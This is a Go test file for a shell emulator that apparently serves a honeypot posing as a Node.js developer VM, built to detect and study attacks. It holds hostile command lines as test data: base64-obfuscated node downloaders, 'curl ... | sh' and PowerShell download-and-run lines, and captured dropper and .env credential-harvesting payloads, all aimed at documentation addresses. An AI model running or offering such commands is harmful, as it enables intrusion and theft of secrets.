package shell

import (
	"encoding/base64"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

// devHost is a Node.js developer's VM like the Vite decoy's: node installed, a project with an
// .env and a node_modules, egress that times out.
func devHost(t testing.TB) *Host {
	h := &Host{Hostname: "bwp-fe-dev01", Addr: "10.20.4.21", Umask: "0002",
		Users:  []User{{Name: "azureuser", UID: 1000, GID: 1000, Home: "/home/azureuser", Shell: "/bin/bash"}},
		Groups: []Group{{Name: "azureuser", GID: 1000}},
		Meta: map[string]string{"/home/azureuser": "0750 azureuser azureuser", "/home/azureuser/app": "0755 azureuser azureuser",
			"/home/azureuser/app/node_modules": "0755 azureuser azureuser", "/home/azureuser/app/node_modules/x": "0755 azureuser azureuser",
			"/home/azureuser/app/.env": "0644 azureuser azureuser", "/home/azureuser/app/package.json": "0644 azureuser azureuser",
			"/home/azureuser/app/node_modules/x/.env.example": "0644 azureuser azureuser"},
		Files: map[string]string{"/home/azureuser/app/.env": "API_KEY=k-test\n", "/home/azureuser/app/package.json": "{}\n",
			"/home/azureuser/app/node_modules/x/.env.example": "A=1\n"},
		Bins: map[string]int64{"/usr/bin/node": 117_000_000}}
	if err := h.Fill(); err != nil {
		t.Fatal(err)
	}
	h.User, h.Cwd, h.Egress, h.Quota = "azureuser", "/home/azureuser/app", "timeout", 1<<20
	return h.Clone()
}

func TestCaseInCommandSubstitution(t *testing.T) {
	for in, want := range map[string]string{
		`x=$(for t in /a/node /b; do case "$t" in */node) echo hit;; esac; done); echo "$x"`: "hit\n",
		`echo $(case a in (a) echo paren;; esac)`:                                            "paren\n",
		`echo $(case b in a) echo no;; *) echo star; esac)`:                                  "star\n",
		`echo $(g() { echo fn; }; g)`:                                                        "fn\n",
		`echo $( (echo sub) )`:                                                               "sub\n",
		`echo "$(echo a) $(echo ")")"`:                                                       "a )\n",
		"echo $(echo a # ) comment\n)":                                                       "a\n",
	} {
		if o := Run(testHost(t), in, ""); o.Stdout != want || o.Exit != 0 || len(o.Uncovered) > 0 {
			t.Errorf("%s: %q %q %d %q", in, o.Stdout, o.Stderr, o.Exit, o.Uncovered)
		}
	}
}

// dash runs a script one command at a time: the lines before a syntax error run (as dash 0.5.11 does).
func TestSyntaxErrorRunsLinesBefore(t *testing.T) {
	for _, c := range []struct {
		in, out, err string
		exit         int
	}{
		{"echo a\necho b\nfor f in $(echo x ( -name y ) | head -1); do echo $f; done\necho c\n", "a\nb\n", "sh: 3: Syntax error: \"(\" unexpected (expecting \")\")\n", 2},
		{"echo a\nx=(1 2)", "a\n", "sh: 2: Syntax error: \"(\" unexpected\n", 2},
		{"echo a\necho b ( c", "a\n", "sh: 2: Syntax error: \"(\" unexpected\n", 2},
		{"for x in 1; do", "", "sh: 1: Syntax error: end of file unexpected (expecting \"done\")\n", 2},
		{"echo a\nfor x in 1; do\n", "a\n", "sh: 3: Syntax error: end of file unexpected (expecting \"done\")\n", 2},
		{"echo a\necho \"b", "a\n", "sh: 2: Syntax error: Unterminated quoted string\n", 2},
		{"echo a\nexit 3\necho (", "a\n", "", 3},
		{"echo a; echo (", "", "sh: 1: Syntax error: \"(\" unexpected\n", 2},
	} {
		if o := Run(testHost(t), c.in, ""); o.Stdout != c.out || o.Stderr != c.err || o.Exit != c.exit || len(o.Uncovered) > 0 {
			t.Errorf("%q: %q %q %d %q", c.in, o.Stdout, o.Stderr, o.Exit, o.Uncovered)
		}
	}
	// bash's arrays stay the model's
	if o := Run(testHost(t), "bash -c 'a=(1 2); echo ${a[1]}'", ""); len(o.Uncovered) == 0 {
		t.Errorf("bash array: %q %q", o.Stdout, o.Stderr)
	}
}

func TestFindExpressions(t *testing.T) {
	for _, c := range []struct{ in, want string }{
		{`find /home/azureuser -maxdepth 4 \( -path "*/node_modules" -o -path /proc \) -prune -o -name ".env*" -type f -print`, "/home/azureuser/app/.env\n"},
		{`find /home/azureuser -name ".env*" -type f | sort`, "/home/azureuser/app/.env\n/home/azureuser/app/node_modules/x/.env.example\n"},
		{`find /home/azureuser/app -maxdepth 1 \( -name "*.json" -o -name .env \) | sort`, "/home/azureuser/app/.env\n/home/azureuser/app/package.json\n"},
		{`find /home/azureuser/app -maxdepth 1 ! -name "*.json" -type f`, "/home/azureuser/app/.env\n"},
		{`find /home/azureuser/app -not -type d -and -name package.json -print`, "/home/azureuser/app/package.json\n"},
		{`find /home -path "*/app/*.env"`, "/home/azureuser/app/.env\n"},
		{`find /home/azureuser/app -mindepth 1 -maxdepth 1 -type d`, "/home/azureuser/app/node_modules\n"},
		{`find /home/azureuser/app -maxdepth 0`, "/home/azureuser/app\n"},
		{`find /home/azureuser/app -iname PACKAGE.JSON -o -false`, "/home/azureuser/app/package.json\n"},
	} {
		if o := Run(devHost(t), c.in, ""); o.Stdout != c.want || len(o.Uncovered) > 0 {
			t.Errorf("%s: %q %q %q", c.in, o.Stdout, o.Stderr, o.Uncovered)
		}
	}
	for _, in := range []string{"find . -name x -o", "find . \\( -name x", "find . -newer x", "find . -name"} {
		if o := Run(devHost(t), in, ""); len(o.Uncovered) == 0 {
			t.Errorf("%s: covered: %q %q", in, o.Stdout, o.Stderr)
		}
	}
}

func TestNodeDownloader(t *testing.T) {
	js := "const http=require('http');const r=http.get('http://203.0.113.5:8089/i.js',x=>{});r.setTimeout(4000,()=>r.destroy());fetch('https://[2001:db8::7]/s')"
	b64 := base64.StdEncoding.EncodeToString([]byte(js))
	for _, cmd := range []string{
		`node -e "eval(Buffer.from('` + b64 + `','base64').toString())" >/dev/null 2>&1; echo $?`,
		`echo "` + js + `" > /tmp/d.js; /usr/bin/node /tmp/d.js; echo $?`,
	} {
		o := Run(devHost(t), cmd, "")
		want := []string{"203.0.113.5:8089", "[2001:db8::7]:443"}
		if o.Stdout != "0\n" || o.Stderr != "" || len(o.Uncovered) > 0 || !slices.Equal(o.Targets, want) || o.Sleep != 8 {
			t.Errorf("%.60s: %q %q %q targets %q sleep %v", cmd, o.Stdout, o.Stderr, o.Uncovered, o.Targets, o.Sleep)
		}
	}
	for _, cmd := range []string{`node -e "console.log(1)"`, "node /tmp/nope.js", "node -v"} {
		if o := Run(devHost(t), cmd, ""); len(o.Uncovered) == 0 {
			t.Errorf("%s: covered: %q %q", cmd, o.Stdout, o.Stderr)
		}
	}
}

func TestDecodeLayers(t *testing.T) {
	inner := "curl -s http://203.0.113.9/x.sh | sh"
	mid := "echo " + base64.StdEncoding.EncodeToString([]byte(inner)) + " | base64 -d | sh"
	got := DecodeLayers("sh -c \"$(echo "+base64.StdEncoding.EncodeToString([]byte(mid))+" | base64 -d)\"", 3)
	if !slices.Equal(got, []string{mid, inner}) {
		t.Errorf("nested: %q", got)
	}
	if got := DecodeLayers("x='"+"6375726c202d73206874747020313a2f2f6578616d706c65"+"'", 1); len(got) != 1 || !strings.HasPrefix(got[0], "curl -s ") {
		t.Errorf("hex: %q", got)
	}
	if got := DecodeLayers(base64.RawURLEncoding.EncodeToString([]byte("wget -qO- https://a.example/?q=1&r=2")), 1); len(got) != 1 {
		t.Errorf("base64url: %q", got)
	}
	// PowerShell's -EncodedCommand: base64 of UTF-16LE
	ps := "iwr http://198.51.100.7:8090/a.exe -OutFile a.exe"
	le := make([]byte, 0, 2*len(ps))
	for _, c := range []byte(ps) {
		le = append(le, c, 0)
	}
	if got := DecodeLayers("powershell -nop -enc "+base64.StdEncoding.EncodeToString(le), 1); !slices.Equal(got, []string{ps}) {
		t.Errorf("-enc: %q", got)
	}
	// binary (a key, a hash) and plain words are no layer; depth bounds the nesting
	if got := DecodeLayers("k=3q2+7wABAgMEBQYHCAkKCwwNDg8QERITFBUWFxgZGhscHR4f rejectUnauthorized /usr/local/bin/node", 3); len(got) != 0 {
		t.Errorf("binary: %q", got)
	}
	s := "id"
	for range 6 {
		s = base64.StdEncoding.EncodeToString([]byte("echo " + s + " | base64 -d | sh"))
	}
	if got := DecodeLayers(s, 3); len(got) != 3 {
		t.Errorf("depth: %d layers", len(got))
	}
}

// The bot of 2026-12-22 sent these through the Vite decoy's execSync (testdata/payloads-20261222;
// the dropper's implant addresses are documentation ones). The emulator runs them as dash does.
func TestPayloads20261222(t *testing.T) {
	read := func(name string) string {
		b, err := os.ReadFile(filepath.Join("testdata", "payloads-20261222", name))
		if err != nil {
			t.Fatal(err)
		}
		return string(b)
	}
	o := Run(devHost(t), read("dropper.sh")+"\n[ -d /tmp/.x ] && echo made", "")
	want := []string{"203.0.113.171:80", "203.0.113.171:8089", "198.51.100.150:8089", "[2001:db8:c007:a4f2::1]:8089", "quiet-harbor-mpeg-sequence.trycloudflare.example:443"}
	slices.Sort(want)
	got := slices.Clone(o.Targets)
	slices.Sort(got)
	if o.Stdout != "seeded\nmade\n" || o.Exit != 0 || len(o.Uncovered) > 0 || !slices.Equal(got, want) || o.Sleep != 20 {
		t.Errorf("dropper: %q %q %d %q targets %q sleep %v", o.Stdout, o.Stderr, o.Exit, o.Uncovered, o.Targets, o.Sleep)
	}
	o = Run(devHost(t), read("harvest1.sh"), "")
	for _, s := range []string{"@@PARENTENV@@\n=== .env\nAPI_KEY=k-test\n", "=== /home/azureuser/app/.env\nAPI_KEY=k-test\n", "@@END@@\n"} {
		if !strings.Contains(o.Stdout, s) || o.Exit != 0 || len(o.Uncovered) > 0 {
			t.Errorf("harvest1: want %q in %q %q %q", s, o.Stdout, o.Stderr, o.Uncovered)
		}
	}
	o = Run(devHost(t), read("harvest2.sh"), "")
	if !strings.HasSuffix(o.Stdout, "@@END@@\n") || o.Exit != 0 || len(o.Uncovered) > 0 {
		t.Errorf("harvest2: %q %q %q", o.Stdout, o.Stderr, o.Uncovered)
	}
	o = Run(devHost(t), read("harvest3.sh"), "")
	if !strings.Contains(o.Stdout, "=== /home/azureuser/app/.env\nAPI_KEY=k-test\n") || strings.Contains(o.Stdout, ".env.example") || !strings.HasSuffix(o.Stdout, "@@CLAUDECREDS@@\n") ||
		o.Stderr != "sh: 9: Syntax error: \"(\" unexpected (expecting \")\")\n" || o.Exit != 2 || len(o.Uncovered) > 0 {
		t.Errorf("harvest3: %q %q %d %q", o.Stdout, o.Stderr, o.Exit, o.Uncovered)
	}
}
